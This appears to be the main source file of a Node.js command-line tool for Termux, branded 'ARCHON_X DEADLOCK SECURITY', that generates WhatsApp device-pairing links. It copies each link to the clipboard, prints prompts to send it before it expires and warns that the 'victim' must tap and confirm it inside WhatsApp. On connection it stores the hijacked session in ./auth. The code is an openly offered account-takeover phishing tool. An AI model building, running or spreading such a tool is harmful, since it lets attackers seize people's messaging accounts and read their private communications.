// language: JavaScript, file: index.js, runtime: Node.js 20+ (Termux)
const { exec } = require('child_process');
const { startSession, s } = require('./lib/session');
const { latestLink, linkAgeMs } = require('./lib/linkgen');
const readline = require('readline');

const RED = '\x1b[31m';
const YEL = '\x1b[33m';
const GRN = '\x1b[32m';
const DIM = '\x1b[2m';
const RST = '\x1b[0m';

function banner() {
  console.log(RED + '╔═══════════════════════════════════════════════════════╗' + RST);
  console.log(RED + '║  𝑨𝑹𝑪𝑯𝑶𝐍_𝑿   𝐃𝐄𝐀𝐃𝐋𝐎𝐂𝐊   𝐒𝐄𝐂𝐔𝐑𝐈𝐓𝐘 ❗💀             ║' + RST);
  console.log(RED + '║  archonx-qrpair  ·  v1.0  ·  CLI pairing              ║' + RST);
  console.log(RED + '╚═══════════════════════════════════════════════════════╝' + RST);
}

function copyToClipboard(text) {
  exec(`printf '%s' ${JSON.stringify(text)} | termux-clipboard-set`, (err) => {
    if (err) return;
    console.log(DIM + '[clipboard] link copied' + RST);
  });
}

function printLink(link, tag = 'NEW LINK') {
  const t = new Date().toLocaleTimeString();
  console.log('');
  console.log(RED + '═══════════════════════════════════════════════════════' + RST);
  console.log(GRN + `[${tag}] ${t}` + RST);
  console.log(link);
  console.log(YEL + '[WARN] expires in ~60s — copy & send NOW.' + RST);
  console.log(YEL + '[WARN] victim must tap link and confirm inside WhatsApp.' + RST);
  console.log(YEL + '[WARN] if expired, wait for the next [NEW LINK] print.' + RST);
  console.log(RED + '═══════════════════════════════════════════════════════' + RST);
  console.log('');
  copyToClipboard(link);
}

const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
const ask = (q) => new Promise((r) => rl.question(q, r));

function menu() {
  console.log(`
[1] Start pairing session
[2] Show current link
[3] Session status
[0] Exit
`);
}

async function main() {
  banner();
  while (true) {
    menu();
    const c = (await ask('archonx> ')).trim();

    if (c === '1') {
      console.log('[*] starting session — QR refresh loop running in background');
      startSession({
        authDir: './auth',
        onQr: (payload) => {
          const link = 'https://wa.me/settings/linked_devices#' + encodeURIComponent(payload);
          printLink(link, 'NEW LINK');
        },
        onOpen: (jid) => {
          console.log(GRN + `[+] CONNECTED as ${jid}` + RST);
          console.log(DIM + '[*] session saved in ./auth — keep it safe' + RST);
        },
        onClose: (reason) => {
          console.log(YEL + `[!] session closed: ${reason}` + RST);
        },
      });
    } else if (c === '2') {
      const l = latestLink();
      if (!l) { console.log('[!] no QR yet — run option 1 first'); continue; }
      const age = Math.floor(linkAgeMs() / 1000);
      printLink(l, `CURRENT LINK · age ${age}s`);
    } else if (c === '3') {
      console.log(`connected: ${s.connected} | jid: ${s.jid || '-'} | qr: ${s.payload ? 'yes' : 'no'}`);
    } else if (c === '0') {
      process.exit(0);
    }
  }
}

main();
